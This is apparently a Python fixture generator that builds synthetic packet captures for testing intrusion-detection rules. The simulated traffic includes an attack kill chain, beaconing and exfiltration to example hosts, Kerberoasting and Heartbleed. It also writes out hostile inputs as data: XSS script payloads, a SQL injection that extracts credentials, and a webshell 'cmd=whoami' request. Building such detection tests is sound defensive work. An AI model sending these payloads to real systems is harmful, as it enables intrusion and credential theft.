    for i in range(40):
        name = "hr\\pay_%02d.xlsx" % i
        s.rename(s.create(name), name + ".enc")
    s.close()
    beacon(cap, a, "93.184.215.96", "update.chain-x.net", T0 + 420, [30] * 13)
    t = T0 + 800
    for spn in spns:
        t = krb_service_ticket(cap, a, "user01", spn, KRB_RC4, t + 1)
    dcom_call(cap, a, KDC, DRSUAPI, 3, T0 + 850, dport=49667)
    for i, v in enumerate((v1, v2, v3)):
        winrm_session(cap, a, v, T0 + 910 + 2 * i)
    bulk_upload(cap, v1, "93.184.215.97", 443, 60 * mb, T0 + 1250)
    s = Smb2Session(cap, v1, FILE_SERVER, "data", T0 + 1300)
    for i in range(40):
        name = "finance\\q%02d.docx" % i
        s.rename(s.create(name), name + ".lockd")
    s.close()
    cap.tick(T0 + 1500)
    cap.write(os.path.join(out, "chain_ext.pcap"))



# --------------------------------------------------------------------------- 메타데이터 선별 전송(T1)

def gen_meta_export(out):
    """선별 전송 대상 프로토콜과 범위·중복 억제·분당 상한 검증용 트래픽.
    .60 클라이언트: Kerberos 로그온 성공 1, RC4 서비스 티켓 1 / NTLM 로그온 성공 1·실패 1
                    SMB 같은 공유 2번 연결(중복 억제) + 파일 이름 변경 1·열기만 1
                    RPC drsuapi 1, ISystemActivator 같은 호출 2번(중복 억제), IOXIDResolver 1(인터페이스 제외)
                    RDP 1, SSH 1
    범위(conn): .61 -> 외부 443(경계), .61 -> 내부 445(관리 포트), .61 -> 내부 8080(제외),
                외부 -> 내부 22(경계)
    분당 상한(conn): .62 -> 외부 443 연결 30개(1분 안)
    """
    cap = Capture()
    c, srv = "10.0.0.60", "10.0.30.5"
    t = T0 + 1
    t = krb_logon_ok(cap, c, "user01", t)
    t = krb_service_ticket(cap, c, "user01", "MSSQLSvc/db01.corp.example:1433", KRB_RC4, t + 1)
    t = ntlm_smb_login(cap, c, srv, "CORP", "user01", True, t + 1)
    t = ntlm_smb_login(cap, c, srv, "CORP", "user02", False, t + 1)
    s = Smb2Session(cap, c, srv, "share", t + 1)
    s.rename(s.create("docs\\a.txt"), "docs\\b.txt")
    s.create("docs\\c.txt")
    t = s.close()
    s = Smb2Session(cap, c, srv, "share", t + 1)
    t = s.close()
    t = dcom_call(cap, c, KDC, DRSUAPI, 3, t + 1, dport=49667)
    t = dcom_call(cap, c, srv, ISYSTEMACTIVATOR, 4, t + 1)
    t = dcom_call(cap, c, srv, ISYSTEMACTIVATOR, 4, t + 1)
    t = dcom_call(cap, c, srv, IOXID_RESOLVER, 5, t + 1)
    t = rdp_connect(cap, c, srv, "administrator", t + 1)
    t = ssh_session(cap, c, srv, t + 1)
    t = tcp_established(cap, "10.0.0.61", "93.184.215.120", 443, t + 1)
    t = tcp_established(cap, "10.0.0.61", srv, 445, t + 1)
    t = tcp_established(cap, "10.0.0.61", srv, 8080, t + 1)
    t = tcp_established(cap, "93.184.215.121", "10.0.0.61", 22, t + 1)
    t = T0 + 125                                    # 새 분 구간에서 시작
    for i in range(30):
        t = tcp_established(cap, "10.0.0.62", "93.184.215.122", 443, t + 1)
    cap.tick(t + 10)                                # 연결 종료 타이머가 같은 분 안에 돌도록
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "meta_export.pcap"))


def gen_meta_summary(out):
    """선별 전송 2차(ssl·http 행 선별, conn·dns 요약) 검증용.
    DNS: .70 같은 질의 5번(요약 1행) + 다른 질의 1, 역방향 조회·예외 도메인(제외), 리졸버 .54 의 질의(제외)
    HTTP: .71 -> 외부 쿼리 문자열 있는 GET 2번(중복 억제 1행, 쿼리 제거), 예외 호스트·내부 서버(제외)
    TLS: .72 -> 외부 SNI 2번(중복 억제 1행), 예외 SNI·내부 서버(제외)
    conn: .73 -> 외부 443 3번(요약 1행 conns=3), 내부 445 2번(관리 포트, 요약 1행), 내부 8080(제외)
    """
    cap = Capture()
    t = T0 + 1
    for i in range(5):
        dns_exchange(cap, "10.0.0.70", "www.example-news.com", 0, t + i, answer="93.184.215.130")
    dns_exchange(cap, "10.0.0.70", "mail.partner.example", 3, t + 6)
    dns_exchange(cap, "10.0.0.70", "5.0.0.10.in-addr.arpa", 3, t + 7)
    dns_exchange(cap, "10.0.0.70", "telemetry.vendor.example", 0, t + 8, answer="93.184.215.139")
    dns_exchange(cap, "10.0.0.54", "www.example-news.com", 0, t + 9, answer="93.184.215.130")
    t = T0 + 20
    for i in range(2):
        t = http_req(cap, "10.0.0.71", "93.184.215.131", "GET", "/download/file.zip?token=SECRET123", t + 1,
                     host="files.example-cdn.net")
    t = http_req(cap, "10.0.0.71", "93.184.215.134", "GET", "/update.bin?id=1", t + 1, host="update.vendor.example")
    t = http_req(cap, "10.0.0.71", "10.0.30.5", "GET", "/intranet?q=1", t + 1)
    for i in range(2):
        t = tls_session(cap, "10.0.0.72", "93.184.215.132", t + 1, sni="api.example-saas.com")
    t = tls_session(cap, "10.0.0.72", "93.184.215.135", t + 1, sni="cdn.vendor.example")
    t = tls_session(cap, "10.0.0.72", "10.0.30.6", t + 1, sni="portal.corp.example")
    for i in range(3):
        t = tcp_established(cap, "10.0.0.73", "93.184.215.133", 443, t + 1)
    for i in range(2):
        t = tcp_established(cap, "10.0.0.73", "10.0.30.5", 445, t + 1)
    t = tcp_established(cap, "10.0.0.73", "10.0.30.5", 8080, t + 1)
    cap.tick(T0 + 300)
    cap.write(os.path.join(out, "meta_summary.pcap"))


def gen_meta_dedup(out):
    """중복 억제 기간 검증용: .80 -> 외부 같은 SNI TLS 를 T+1, T+60, T+3700(1시간 지난 뒤) 세 번."""
    cap = Capture()
    for dt in (1, 60, 3700):
        tls_session(cap, "10.0.0.80", "93.184.215.140", T0 + dt, sni="app.example-saas.com")
    cap.tick(T0 + 3800)
    cap.write(os.path.join(out, "meta_dedup.pcap"))


def gen_meta_dns_qtypes(out):
    """dns_summary 가 (출발지, 등록 도메인) 하나로 질의 유형·결과를 묶는지: .90 이 같은 도메인에 A·AAAA(성공), 다른 이름 A(NXDOMAIN)."""
    cap = Capture()
    c, t = "10.0.0.90", T0 + 1
    for qname, qtype, rcode, ans in (("www.example-mixed.com", "A", 0, "93.184.215.150"),
                                     ("www.example-mixed.com", "AAAA", 0, "2001:db8::150"),
                                     ("api.example-mixed.com", "A", 3, None)):
        qid, sport = RNG.randint(1, 65535), RNG.randint(20000, 60000)
        cap.add(cap.l3(c, DNS_SERVER) / UDP(sport=sport, dport=53)
                / DNS(id=qid, rd=1, qd=DNSQR(qname=qname, qtype=qtype)), t)
        an = DNSRR(rrname=qname, type=qtype, ttl=60, rdata=ans) if ans else None
        cap.add(cap.l3(DNS_SERVER, c) / UDP(sport=53, dport=sport)
                / DNS(id=qid, qr=1, rd=1, ra=1, rcode=rcode, qd=DNSQR(qname=qname, qtype=qtype), an=an), t + 0.002)
        t += 1
    cap.tick(T0 + 60)
    cap.write(os.path.join(out, "meta_dns_qtypes.pcap"))


# --------------------------------------------------------------------------- 확산 근거의 계정·uid (auth_context)

def gen_lateral_auth(out):
    """확산 근거에 계정이 붙는지: NTLM 로그인 후 관리 공유(.60), HTTP 티켓 후 WinRM(.61),
    cifs 티켓 후 관리 공유(.62), 인증 없이 관리 공유(.63, 계정 없음)."""
    cap = Capture()
    t = T0 + 1
    targets = ["10.0.30.%d" % i for i in range(11, 14)]
    for dst in targets:                                      # .60: 대상마다 NTLM 로그인 -> ADMIN$
        t = ntlm_smb_login(cap, "10.0.0.60", dst, "CORP", "admin01", True, t + 1)
        t = smb_tree_connect(cap, "10.0.0.60", dst, "ADMIN$", t + 0.5)
    for i, dst in enumerate(targets):                        # .61: HTTP/ 서비스 티켓(opsadmin) -> WinRM
        t = krb_service_ticket(cap, "10.0.0.61", "opsadmin", "HTTP/srv%02d.corp.example" % (i + 11), KRB_AES256, t + 1)
        t = winrm_session(cap, "10.0.0.61", dst, t + 0.5)
    for i, dst in enumerate(targets):                        # .62: cifs/ 서비스 티켓(backupop) -> C$
        t = krb_service_ticket(cap, "10.0.0.62", "backupop", "cifs/srv%02d.corp.example" % (i + 11), KRB_AES256, t + 1)
        t = smb_tree_connect(cap, "10.0.0.62", dst, "C$", t + 0.5)
    for dst in targets:                                      # .63: 인증 없이 ADMIN$ -> 계정 없음
        t = smb_tree_connect(cap, "10.0.0.63", dst, "ADMIN$", t + 1)
    cap.tick(T0 + 900)
    cap.write(os.path.join(out, "lateral_auth.pcap"))



# --------------------------------------------------------------------------- 24 QUIC(HTTP/3)

QUIC_V1_SALT = bytes.fromhex("38762cf7f55934b34d179ae6a4c80cadccbb7f0a")


def hkdf_expand_label(secret, label, length):
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.hkdf import HKDFExpand
    full = b"tls13 " + label
    info = struct.pack(">H", length) + bytes([len(full)]) + full + b"\x00"
    return HKDFExpand(hashes.SHA256(), length, info).derive(secret)


def quic_initial_keys(dcid, is_client):
    """RFC 9001 5.2: 원래 DCID 로 만든 Initial 키(key, iv, hp)."""
    import hmac
    import hashlib
    initial = hmac.new(QUIC_V1_SALT, dcid, hashlib.sha256).digest()
    secret = hkdf_expand_label(initial, b"client in" if is_client else b"server in", 32)
    return (hkdf_expand_label(secret, b"quic key", 16), hkdf_expand_label(secret, b"quic iv", 12),
            hkdf_expand_label(secret, b"quic hp", 16))


def quic_varint(v):
    if v < 64:
        return bytes([v])
    if v < 16384:
        return struct.pack(">H", 0x4000 | v)
    return struct.pack(">I", 0x80000000 | v)


def quic_initial(odcid, dcid, scid, crypto, is_client, pn=0, pad_to=1200):
    """CRYPTO 프레임 하나를 담은 QUIC v1 Initial 패킷(암호화·헤더 보호 적용)."""
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    key, iv, hp = quic_initial_keys(odcid, is_client)
    payload = b"\x06" + quic_varint(0) + quic_varint(len(crypto)) + crypto
    pn_len = 2
    hdr_fixed = (bytes([0xC0 | (pn_len - 1)]) + struct.pack(">I", 1) + bytes([len(dcid)]) + dcid
                 + bytes([len(scid)]) + scid + quic_varint(0))
    if is_client:   # 클라이언트 Initial 은 UDP 1200바이트 이상(PADDING 프레임 0x00)
        payload += b"\x00" * max(0, pad_to - (len(hdr_fixed) + 2 + pn_len + len(payload) + 16))
    hdr = hdr_fixed + quic_varint(pn_len + len(payload) + 16) + struct.pack(">H", pn)
    nonce = bytes(a ^ b for a, b in zip(iv, pn.to_bytes(12, "big")))
    ct = AESGCM(key).encrypt(nonce, payload, hdr)
    pn_off = len(hdr) - pn_len
    sample = ct[4 - pn_len:4 - pn_len + 16]
    mask = Cipher(algorithms.AES(hp), modes.ECB()).encryptor().update(sample)
    out = bytearray(hdr + ct)
    out[0] ^= mask[0] & 0x0F
    for i in range(pn_len):
        out[pn_off + i] ^= mask[1 + i]
    return bytes(out)


def quic_session(cap, src, dst, t, sni, dport=443):
    """QUIC 핸드셰이크 앞부분: 클라이언트 Initial(ClientHello) + 서버 Initial(ServerHello)."""
    sport = RNG.randint(40000, 60000)
    odcid, cscid, sscid = rand_bytes(8), rand_bytes(8), rand_bytes(8)
    ch = client_hello(sni, ciphers=(0x1301, 0x1302))[5:]        # QUIC 은 TLS 레코드 없이 핸드셰이크 메시지
    sh = tls_hs(2, b"\x03\x03" + rand_bytes(32) + b"\x00" + struct.pack(">H", 0x1301) + b"\x00")
    cap.add(cap.l3(src, dst) / UDP(sport=sport, dport=dport) / Raw(quic_initial(odcid, odcid, cscid, ch, True)), t)
    cap.add(cap.l3(dst, src) / UDP(sport=dport, dport=sport) / Raw(quic_initial(odcid, cscid, sscid, sh, False)),
            t + 0.02)
    return t + 0.05


def gen_quic(out):
    """HTTP/3(QUIC, 443/udp)는 표준 포트(.95, 미탐), 다른 UDP 포트의 QUIC 은 비표준(.96, 탐지)."""
    cap = Capture()
    t = quic_session(cap, "10.0.0.95", "93.184.215.170", T0 + 1, "www.example-h3.com")
    t = quic_session(cap, "10.0.0.96", "93.184.215.171", t + 1, "quic.example-odd.net", dport=4433)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "nonstd_quic.pcap"))



# --------------------------------------------------------------------------- 02/24 정상 서비스 포트(오탐 회귀)

def gen_service_ports(out):
    """TLS 전용 서비스 포트(.97 APNs 5223, .98 FCM 5228, .99 NTS 4460)와 HTTP 프록시 CONNECT 터널 안의 TLS(.100, 80)는
    비표준 포트 미탐, 대조군 TLS 4444(.101)는 탐지. Windows 배달 최적화 7680 으로 30대 연결(.102)은 호스트 스캔 미탐."""
    cap = Capture()
    t = T0 + 1
    for src, dst, port, sni in (("10.0.0.97", "93.184.215.180", 5223, "courier.push.example-apple.com"),
                                ("10.0.0.98", "93.184.215.181", 5228, "mtalk.example-google.com"),
                                ("10.0.0.99", "93.184.215.182", 4460, "nts.example-time.net"),
                                ("10.0.0.101", "93.184.215.184", 4444, "c2.example-odd.net")):
        t = tls_session(cap, src, dst, t + 1, sni=sni, dport=port)
    s = Tcp(cap, "10.0.0.100", "93.184.215.183", 80)        # 프록시 CONNECT -> 200 -> 같은 연결에서 TLS
    t = s.handshake(t + 1)
    t = s.client_send(b"CONNECT www.example-site.com:443 HTTP/1.1\r\nHost: www.example-site.com:443\r\n\r\n", t)
    t = s.server_send(b"HTTP/1.1 200 Connection established\r\n\r\n", t + 0.01)
    t = s.client_send(client_hello("www.example-site.com"), t + 0.01)
    t = s.server_send(server_hello(), t + 0.02)
    t = s.client_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(40)), t + 0.01)
    t = s.close(t + 0.01)
    host_scan(cap, "10.0.0.102", ["10.0.1.%d" % i for i in range(1, 31)], 7680, t + 1)
    cap.tick(t + 90)
    cap.write(os.path.join(out, "service_ports.pcap"))



# --------------------------------------------------------------------------- 자산 식별 PTR(클래스 없는 역방향 위임)

def gen_ptr_classless(out):
    """정규 PTR(5.0.0.10.in-addr.arpa -> pc05)은 dns_name 신호, RFC 2317 위임 이름(71.64/27.37.40.113.in-addr.arpa)은
    오류 없이 무시."""
    cap = Capture()
    t = T0 + 1
    for qname, target in (("5.0.0.10.in-addr.arpa", "pc05.corp.example"),
                          ("71.64/27.37.40.113.in-addr.arpa", "mail.example-isp.net")):
        qid, sport = RNG.randint(1, 65535), RNG.randint(20000, 60000)
        cap.add(cap.l3("10.0.0.91", DNS_SERVER) / UDP(sport=sport, dport=53)
                / DNS(id=qid, rd=1, qd=DNSQR(qname=qname, qtype="PTR")), t)
        cap.add(cap.l3(DNS_SERVER, "10.0.0.91") / UDP(sport=53, dport=sport)
                / DNS(id=qid, qr=1, rd=1, ra=1, qd=DNSQR(qname=qname, qtype="PTR"),
                      an=DNSRR(rrname=qname, type="PTR", ttl=60, rdata=target)), t + 0.002)
        t += 1
    cap.tick(t + 60)
    cap.write(os.path.join(out, "ptr_classless.pcap"))



# --------------------------------------------------------------------------- 25 식별 안 된 프로토콜의 외부 통신

def gen_unknown_proto(out):
    """역방향 셸 같은 미식별 TCP. 테스트 설정(임계 100KB·2분·10KB) 기준:
    .110 444 대량 송신(탐지, 연결 중 임계), .116 캡처 손실로 데이터 대부분이 빠진 대량 송신(탐지, 종료 때 판정),
    .114 대화형 2분 30초(탐지), .111 소량(미탐), .112 443 포트(미탐), .113 HTTP 로 식별(미탐), .115 내부 -> 내부(미탐)."""
    cap = Capture()
    t = T0 + 1
    for src, dst, port, size in (("10.0.0.110", "93.184.215.190", 444, 120000),
                                 ("10.0.0.111", "93.184.215.191", 444, 5000),
                                 ("10.0.0.112", "93.184.215.192", 443, 120000),
                                 ("10.0.0.115", "10.0.50.5", 444, 120000)):
        s_ = Tcp(cap, src, dst, port)
        t = s_.handshake(t + 1)
        t = s_.client_send(b"\x00\x01" + rand_bytes(size), t)
        t = s_.server_send(rand_bytes(300), t + 0.01)
        t = s_.close(t + 0.01)
    s_ = Tcp(cap, "10.0.0.113", "93.184.215.193", 8081)        # HTTP 로 식별되는 대량 업로드
    t = s_.handshake(t + 1)
    body = rand_bytes(120000)
    t = s_.client_send(b"POST /upload HTTP/1.1\r\nHost: up.example-odd.net:8081\r\nContent-Length: %d\r\n\r\n" % len(body) + body, t)
    t = s_.server_send(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok", t + 0.01)
    t = s_.close(t + 0.01)
    s_ = Tcp(cap, "10.0.0.116", "93.184.215.196", 444)         # 캡처 손실: 보이는 데이터 2KB, 시퀀스는 150KB 진행
    t = s_.handshake(t + 1)
    t = s_.client_send(b"\x00\x02" + rand_bytes(2000), t, skip=150000)
    t = s_.server_send(rand_bytes(200), t + 0.01)
    t = s_.close(t + 0.01)
    s_ = Tcp(cap, "10.0.0.114", "93.184.215.194", 5555)        # 대화형: 10초마다 명령·응답, 2분 30초
    t0 = s_.handshake(t + 1)
    for i in range(16):
        tt = s_.client_send(b"\x00\x03" + rand_bytes(400), t0 + i * 10)
        s_.server_send(rand_bytes(600), tt + 0.05)
    t = s_.close(t0 + 155)
    cap.tick(t + 120)
    cap.write(os.path.join(out, "unknown_proto.pcap"))



# --------------------------------------------------------------------------- 26 SSH·FTP 무차별 대입

def ftp_session(cap, src, dst, t, tries, success=False, users=("admin",)):
    """FTP 로그인 시도: USER/PASS 마다 530, success 면 마지막에 230."""
    s = Tcp(cap, src, dst, 21)
    t = s.handshake(t)
    t = s.server_send(b"220 FTP server ready\r\n", t + 0.01)
    for i in range(tries):
        u = users[i % len(users)]
        t = s.client_send(b"USER %s\r\n" % u.encode(), t + 0.05)
        t = s.server_send(b"331 Password required\r\n", t + 0.01)
        t = s.client_send(b"PASS guess%03d\r\n" % i, t + 0.05)
        t = s.server_send(b"530 Login incorrect.\r\n", t + 0.2)
    if success:
        t = s.client_send(b"USER %s\r\n" % users[0].encode(), t + 0.05)
        t = s.server_send(b"331 Password required\r\n", t + 0.01)
        t = s.client_send(b"PASS right\r\n", t + 0.05)
        t = s.server_send(b"230 Login successful.\r\n", t + 0.05)
    t = s.client_send(b"QUIT\r\n", t + 0.05)
    t = s.server_send(b"221 Goodbye.\r\n", t + 0.01)
    return s.close(t + 0.01)


def gen_bruteforce(out):
    """.132 -> SSH 25회(탐지, 임계 20), .133 -> SSH 5회(미탐), .130 -> FTP 530 12회·계정 3개(탐지, 임계 10),
    .131 -> FTP 530 3회 뒤 성공(미탐)."""
    cap = Capture()
    t = T0 + 1
    for _ in range(25):
        t = ssh_session(cap, "10.0.0.132", "10.0.60.22", t + 2)
    for _ in range(5):
        t = ssh_session(cap, "10.0.0.133", "10.0.60.22", t + 2)
    t = ftp_session(cap, "10.0.0.130", "10.0.60.21", t + 1, 12, users=("admin", "root", "ftpuser"))
    t = ftp_session(cap, "10.0.0.131", "10.0.60.21", t + 1, 3, success=True)
    cap.tick(t + 400)
    cap.write(os.path.join(out, "bruteforce.pcap"))


# --------------------------------------------------------------------------- 27 Heartbleed

def hb_client_hello():
    """하트비트 확장(0x000f, peer_allowed_to_send)을 넣은 TLS 1.1 ClientHello."""
    exts = tls_ext(0x000F, b"\x01") + tls_ext(0x000D, b"\x00\x04\x04\x01\x05\x01")
    ciphers = (0xC014, 0x0035, 0x002F)
    body = (b"\x03\x02" + rand_bytes(32) + b"\x00"
            + struct.pack(">H", 2 * len(ciphers)) + b"".join(struct.pack(">H", c) for c in ciphers)
            + b"\x01\x00" + struct.pack(">H", len(exts)) + exts)
    return tls_record(22, tls_hs(1, body), ver=0x0301)


def hb_server_hello():
    exts = tls_ext(0x000F, b"\x01")
    body = b"\x03\x02" + rand_bytes(32) + b"\x00" + struct.pack(">H", 0x0035) + b"\x00" + struct.pack(">H", len(exts)) + exts
    return tls_record(22, tls_hs(2, body) + tls_hs(14, b""), ver=0x0302)


def hb_session(cap, src, dst, t, req, resp):
    """핸드셰이크 앞부분 뒤 평문 하트비트 요청/응답(레코드 타입 24). req·resp = (페이로드 선언 길이, 실제 바이트) 또는 None."""
    s = Tcp(cap, src, dst, 443)
    t = s.handshake(t)
    t = s.client_send(hb_client_hello(), t)
    t = s.server_send(hb_server_hello(), t + 0.02)
    if req:
        plen, data = req
        t = s.client_send(tls_record(24, b"\x01" + struct.pack(">H", plen) + data, ver=0x0302), t + 0.01)
    if resp:
        plen, data = resp
        t = s.server_send(tls_record(24, b"\x02" + struct.pack(">H", plen) + data, ver=0x0302), t + 0.01)
    return s.close(t + 0.05)


def hb_enc_session(cap, src, dst, t, beats):
    """TLS 1.2 핸드셰이크 완료(서버가 하트비트 확장 수락) 뒤 암호화된 하트비트(레코드 타입 24).
    beats = [(요청 레코드 길이, 응답 레코드 길이 또는 None), ...]. Heartleech 기본 동작과 같은 형태."""
    s = Tcp(cap, src, dst, 443)
    t = s.handshake(t)
    t = s.client_send(hb_client_hello(), t)
    exts = tls_ext(0x000F, b"\x01")
    body = b"\x03\x03" + rand_bytes(32) + b"\x00" + struct.pack(">H", 0x0035) + b"\x00" + struct.pack(">H", len(exts)) + exts
    t = s.server_send(tls_record(22, tls_hs(2, body) + tls_hs(14, b"")), t + 0.02)
    t = s.client_send(tls_record(22, tls_hs(16, rand_bytes(130)))
                      + tls_record(20, b"\x01") + tls_record(22, rand_bytes(64)), t + 0.01)
    t = s.server_send(tls_record(20, b"\x01") + tls_record(22, rand_bytes(64)), t + 0.01)
    t = s.client_send(tls_record(23, rand_bytes(96)), t + 0.05)
    t = s.server_send(tls_record(23, rand_bytes(256)), t + 0.05)
    for req, resp in beats:
        t = s.client_send(tls_record(24, rand_bytes(req)), t + 0.5)
        if resp:
            t = s.server_send(tls_record(24, rand_bytes(resp)), t + 0.01)
    return s.close(t + 0.05)


def gen_heartbleed(out):
    """.140 과다 읽기 요청(선언 16384, 실제 0) + 16KB 응답(성공), .141 과다 읽기 요청만(시도),
    .142 정상 하트비트(선언 16 = 실제 16 + 패딩 16, 같은 크기 응답, 미탐), .143 하트비트 없는 TLS(미탐)."""
    cap = Capture()
    t = T0 + 1
    t = hb_session(cap, "10.0.0.140", "10.0.60.30", t + 1, (0x4000, b""), (0x4000, rand_bytes(0x4000)))
    t = hb_session(cap, "10.0.0.141", "10.0.60.31", t + 1, (0x4000, b""), None)
    body = rand_bytes(16)
    t = hb_session(cap, "10.0.0.142", "10.0.60.32", t + 1, (16, body + rand_bytes(16)), (16, body + rand_bytes(16)))
    t = hb_session(cap, "10.0.0.143", "10.0.60.33", t + 1, None, None)
    # 암호화된 하트비트: .144 작은 요청 3회에 16KB 응답(성공), .145 같은 크기 응답(정상 keep-alive, 미탐),
    # .146 응답 없는 요청 5회(패치된 서버가 버림, 시도)
    t = hb_enc_session(cap, "10.0.0.144", "10.0.60.34", t + 1, [(64, 16448)] * 3)
    t = hb_enc_session(cap, "10.0.0.145", "10.0.60.35", t + 1, [(64, 64)] * 3)
    t = hb_enc_session(cap, "10.0.0.146", "10.0.60.36", t + 1, [(64, None)] * 5)
    cap.tick(t + 60)
    cap.write(os.path.join(out, "heartbleed.pcap"))



# --------------------------------------------------------------------------- 08 오탐 튜닝: AWS 로드밸런서 이름

def gen_dns_elb(out):
    """.116: AWS 로드밸런서 이름(<이름>-<10자리 숫자>.<리전>.elb.amazonaws.com) 고유 80개 A 질의 -> 기본 예외로 미탐.
    CIC-IDS2017 5일 동안 내부 리졸버·PC 가 광고 서버 ELB 이름을 대량 조회해 DNS_Tunneling 9건이 나온 형태."""
    cap = Capture()
    t = T0
    names = ["adserver-balancer", "acds-prod-us-east-1-ext-a", "bdex-prod-elb", "adtechjp-ads",
             "alb-we-conversion", "adservers-users-1", "aws-p-or-ask-cassandra-3", "rtb-bidder-prod"]
    regions = ["us-east-1", "us-west-2", "ap-northeast-1", "eu-west-1"]
    digits = "0123456789"
    for i in range(80):
        q = "%s-%s.%s.elb.amazonaws.com" % (names[i % len(names)], rand_from(digits, 10), regions[i % len(regions)])
        dns_query_only(cap, "10.0.0.116", q, "A", t + i * 1.5)
    cap.tick(T0 + 11 * 60)
    cap.write(os.path.join(out, "dns_elb.pcap"))



# --------------------------------------------------------------------------- 28 XSS / 29 웹 로그인 무차별 대입

def http_exchange(cap, src, dst, method, uri, t, body=b"", headers="", status="200 OK",
                  ctype="application/x-www-form-urlencoded", host="intranet.corp.example"):
    """HTTP 요청 1건과 응답(상태 코드 지정) 1건을 한 TCP 연결로."""
    s = Tcp(cap, src, dst, 80)
    t = s.handshake(t)
    head = "%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n%s" % (method, uri, host, headers)
    if body:
        head += "Content-Type: %s\r\nContent-Length: %d\r\n" % (ctype, len(body))
    t = s.client_send(head.encode() + b"\r\n" + body, t)
    t = s.server_send(("HTTP/1.1 %s\r\nContent-Length: 2\r\nContent-Type: text/html\r\n\r\nok" % status).encode(), t + 0.02)
    return s.close(t + 0.01)


def gen_web_xss_bf(out):
    """XSS: .150 URI <script>(탐지), .151 POST 본문 onerror 핸들러(탐지), .152 굵은 글씨 태그 + alert( 단어(미탐),
    .153 서식 있는 글(미탐), .154 외부 사이트로 보낸 <script>(내부 서버 아님, 미탐).
    웹 로그인 무차별 대입: .160 GET 로그인 비밀번호 30가지(탐지, DVWA brute 형태), .161 같은 비밀번호 30회(미탐),
    .162 JSON 로그인 비밀번호 25가지(탐지), .163 Basic 인증 401 25회(탐지), .164 NTLM 401 25회(미탐),
    .165 비밀번호 10가지(임계 미만, 미탐)."""
    import base64
    cap = Capture()
    t = T0 + 1
    W = WEB_SERVER
    t = http_exchange(cap, "10.0.0.150", W, "GET",
                      "/dvwa/vulnerabilities/xss_r/?name=%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E", t + 1)
    t = http_exchange(cap, "10.0.0.151", W, "POST", "/dvwa/vulnerabilities/xss_s/", t + 1,
                      body=b"txtName=kim&mtxMessage=%3Cimg+src%3Dx+onerror%3Dalert%281%29%3E&btnSign=Sign+Guestbook")
    t = http_exchange(cap, "10.0.0.152", W, "GET", "/search?q=%3Cb%3Ehello%3C%2Fb%3E+alert%28+price", t + 1)
    t = http_exchange(cap, "10.0.0.153", W, "POST", "/board/write", t + 1,
                      body=b"title=notes&content=%3Cp%3EMeeting+%3Cb%3Enotes%3C%2Fb%3E+for+%3Ci%3Eonline%3C%2Fi%3E+users%3C%2Fp%3E")
    t = http_exchange(cap, "10.0.0.154", "93.184.215.50", "GET", "/q?x=%3Cscript%3Ealert(1)%3C/script%3E", t + 1,
                      host="www.example.com")
    for i in range(30):
        t = http_exchange(cap, "10.0.0.160", W, "GET",
                          "/dvwa/vulnerabilities/brute/?username=admin&password=guess%03d&Login=Login" % i, t + 2)
    for i in range(30):
        t = http_exchange(cap, "10.0.0.161", W, "POST", "/login", t + 2, body=b"username=alice&password=Secret1")
    for i in range(25):
        t = http_exchange(cap, "10.0.0.162", W, "POST", "/api/login", t + 2, ctype="application/json",
                          body=('{"username": "bob", "password": "p%03d"}' % i).encode())
    for i in range(25):
        cred = base64.b64encode(("user%02d:pw%02d" % (i, i)).encode()).decode()
        t = http_exchange(cap, "10.0.0.163", W, "GET", "/admin/", t + 2,
                          headers="Authorization: Basic %s\r\n" % cred, status="401 Unauthorized")
    for i in range(25):
        t = http_exchange(cap, "10.0.0.164", W, "GET", "/ews/exchange.asmx", t + 2,
                          headers="Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAKAGFKAAAADw==\r\n",
                          status="401 Unauthorized")
    for i in range(10):
        t = http_exchange(cap, "10.0.0.165", W, "POST", "/login", t + 2, body=("username=carol&password=try%02d" % i).encode())
    cap.tick(T0 + 11 * 60)
    cap.write(os.path.join(out, "web_xss_bf.pcap"))



# --------------------------------------------------------------------------- 공격 스토리: 7단계 전부(초기 침투 포함)

def gen_killchain_story(out):
    """한 공격자가 7단계를 모두 거치는 시나리오(T = pcap 시작 기준 초). 통합 리포트의 공격 스토리 확인용.

    공격자 A(172.16.0.66, NAT 뒤 외부 공격자 형태)
      T1    정찰      A -> 웹서버 W 포트 30개 스캔(Port_Scan)
      T60   초기 침투  A -> W SQL 인젝션(SQL_Injection), T70 업로드한 웹쉘로 명령 실행(Webshell_Access)
    침해된 웹서버 W(10.0.10.81, 초기 침투 대상이라 스토리에 이어짐)
      T120  C2        W -> 93.184.215.140 30초 주기 HTTP 콜백 14회(~T510 HTTP_Beaconing)
      T540  자격증명   W -> KDC RC4 서비스 티켓 6개(Kerberoasting, 10분 창 끝)
      T600  확산      W -> V1·V2 ADMIN$·C$ 접근(1분 창 끝 SMB_Admin_Share, 피해 host 2대)
    확산 대상
      T700  유출      V1(10.0.20.31) -> 93.184.215.141 60MB 업로드(Exfil_Large_Transfer·Exfil_Volume_Aggregate)
      T760  영향      V2(10.0.20.32) -> 파일 서버 40개 .lockd 이름 변경 + 랜섬 노트 6곳(SMB_Ransomware)
    """
    mb = 1024 * 1024
    cap = Capture()
    a, w, v1, v2 = "172.16.0.66", "10.0.10.81", "10.0.20.31", "10.0.20.32"
    port_scan(cap, a, w, range(8000, 8030), T0 + 1)
    http_req(cap, a, w, "GET", "/shop/item.php?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", T0 + 60)
    http_req(cap, a, w, "GET", "/uploads/img_cache.php?cmd=whoami", T0 + 70)
    beacon(cap, w, "93.184.215.140", "cdn.update-check.net", T0 + 120, [30] * 13)
    t = T0 + 540
    for i in range(1, 7):
        t = krb_service_ticket(cap, w, "svc_web", "MSSQLSvc/db%02d.corp.example:1433" % i, KRB_RC4, t + 1)
    smb_tree_connect(cap, w, v1, "ADMIN$", T0 + 600)
    smb_tree_connect(cap, w, v2, "C$", T0 + 602)
    bulk_upload(cap, v1, "93.184.215.141", 443, 60 * mb, T0 + 700)
